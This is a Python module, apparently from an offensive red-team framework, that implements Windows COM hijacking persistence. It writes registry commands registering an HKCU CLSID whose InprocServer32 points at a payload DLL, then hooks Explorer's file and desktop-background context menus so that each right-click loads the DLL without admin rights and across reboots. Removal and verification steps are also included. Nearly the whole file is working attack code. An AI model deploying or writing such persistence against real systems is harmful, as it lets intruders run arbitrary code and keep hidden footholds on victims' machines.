"""Windows COM hijacking persistence (HKCU CLSID + context menu handler).

Registers a COM class under HKCU\\Software\\Classes\\CLSID pointing InprocServer32
at a payload DLL, then hooks Explorer's context menu so right-clicking files or
the desktop/folder background instantiates the class and loads the DLL - no
admin needed, survives reboot. Modeled on RightHand-Persistence /
Offensive-COM research (CVE-2026-21509 style shell extension abuse).

References:
- https://github.com/i014n/RightHand-Persistence
- https://github.com/An0nUD4Y/Offensive-COM
"""

from __future__ import annotations

import re
from typing import Dict, List

from ..base import SairentoTechnique, name_param, no_quotes_newlines, payload_param
from ...core.models import Param, ShellStep, Step

CLSID_BASE = r"HKCU\Software\Classes\CLSID"
GUID_CORE_RE = r"^[0-9a-fA-F]{8}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{4}-[0-9a-fA-F]{12}$"
TARGETS = ("files", "background", "both")


def _norm_clsid(value: str) -> str:
    """Return the CLSID wrapped in braces (registry convention)."""
    value = (value or "").strip()
    if not value.startswith("{"):
        value = "{" + value
    if not value.endswith("}"):
        value = value + "}"
    return value


class ComHijackTechnique(SairentoTechnique):
    id = "win-com-hijack"
    name = "COM Hijack (HKCU CLSID)"
    platform = "windows"
    privilege = "user"
    difficulty = 3
    summary = (
        "Registers a COM class in HKCU whose InprocServer32 is a payload DLL and hooks "
        "Explorer's context menu, so right-clicking files or the desktop/folder background "
        "loads the DLL at user privilege. No admin, survives reboot."
    )
    params = [
        name_param(),
        Param(
            "clsid",
            "COM CLSID",
            default="{B7C4A9F2-3D61-4E88-9A2C-5F1D0B7E4A63}",
            help="CLSID to register/hijack, braces optional, e.g. {12345678-1234-1234-1234-123456789ABC}",
            required=True,
            identity=True,
        ),
        Param(
            "target",
            "Menu target",
            default="files",
            help="Where the context-menu hook is added: files, background, or both",
        ),
        payload_param(r"C:\Tools\payload.dll"),
    ]

    def extra_validate(self, params: Dict[str, str], action: str) -> List[str]:
        errors: List[str] = []
        core = _norm_clsid(params.get("clsid", "")).strip("{}")
        if core and not re.match(GUID_CORE_RE, core):
            errors.append("parameter 'clsid' must be a GUID like {12345678-1234-1234-1234-123456789ABC}")
        if action == "install":
            target = (params.get("target") or "").strip().lower()
            if target and target not in TARGETS:
                errors.append("parameter 'target' must be 'files', 'background' or 'both'")
        errors.extend(no_quotes_newlines(params, ["payload"]))
        return errors

    def install_steps(self, ctx, params) -> List[Step]:
        clsid = _norm_clsid(params["clsid"])
        payload = params["payload"]
        name = params["name"].strip()
        target = (params.get("target") or "files").strip().lower()
        clsid_key = f"{CLSID_BASE}\\{clsid}"
        steps = [
            ShellStep(
                f'reg add "{clsid_key}" /ve /t REG_SZ /d "Sairento COM handler ({name})" /f',
                "Register COM class description",
            ),
            ShellStep(
                f'reg add "{clsid_key}\\InprocServer32" /ve /t REG_SZ /d "{payload}" /f',
                "Point CLSID at payload DLL",
            ),
            ShellStep(
                f'reg add "{clsid_key}\\InprocServer32" /v "ThreadingModel" /t REG_SZ /d "Both" /f',
                "Set ThreadingModel",
            ),
        ]
        if target in ("files", "both"):
            steps.append(
                ShellStep(
                    f'reg add "HKCU\\Software\\Classes\\*\\shellex\\ContextMenuHandlers\\{name}" '
                    f'/ve /t REG_SZ /d "{clsid}" /f',
                    "Hook file context menu (right-click files)",
                )
            )
        if target in ("background", "both"):
            steps.append(
                ShellStep(
                    f'reg add "HKCU\\Software\\Classes\\Directory\\background\\shellex\\ContextMenuHandlers\\{name}" '
                    f'/ve /t REG_SZ /d "{clsid}" /f',
                    "Hook desktop/folder background context menu",
                )
            )
        return steps

    def remove_steps(self, ctx, params) -> List[Step]:
        clsid = _norm_clsid(params["clsid"])
        name = params["name"].strip()
        return [
            ShellStep(
                f'reg delete "{CLSID_BASE}\\{clsid}" /f >nul 2>&1',
                "Delete COM class key",
                ignore_error=True,
            ),
            ShellStep(
                f'reg delete "HKCU\\Software\\Classes\\*\\shellex\\ContextMenuHandlers\\{name}" '
                f"/f >nul 2>&1",
                "Delete file context menu hook",
                ignore_error=True,
            ),
            ShellStep(
                f'reg delete "HKCU\\Software\\Classes\\Directory\\background\\shellex\\ContextMenuHandlers\\{name}" '
                f"/f >nul 2>&1",
                "Delete background context menu hook",
                ignore_error=True,
            ),
        ]

    def verify_steps(self, ctx, params) -> List[Step]:
        clsid = _norm_clsid(params["clsid"])
        return [
            ShellStep(
                f'reg query "{CLSID_BASE}\\{clsid}\\InprocServer32" /ve >nul 2>&1',
                "Query CLSID InprocServer32",
            ),
        ]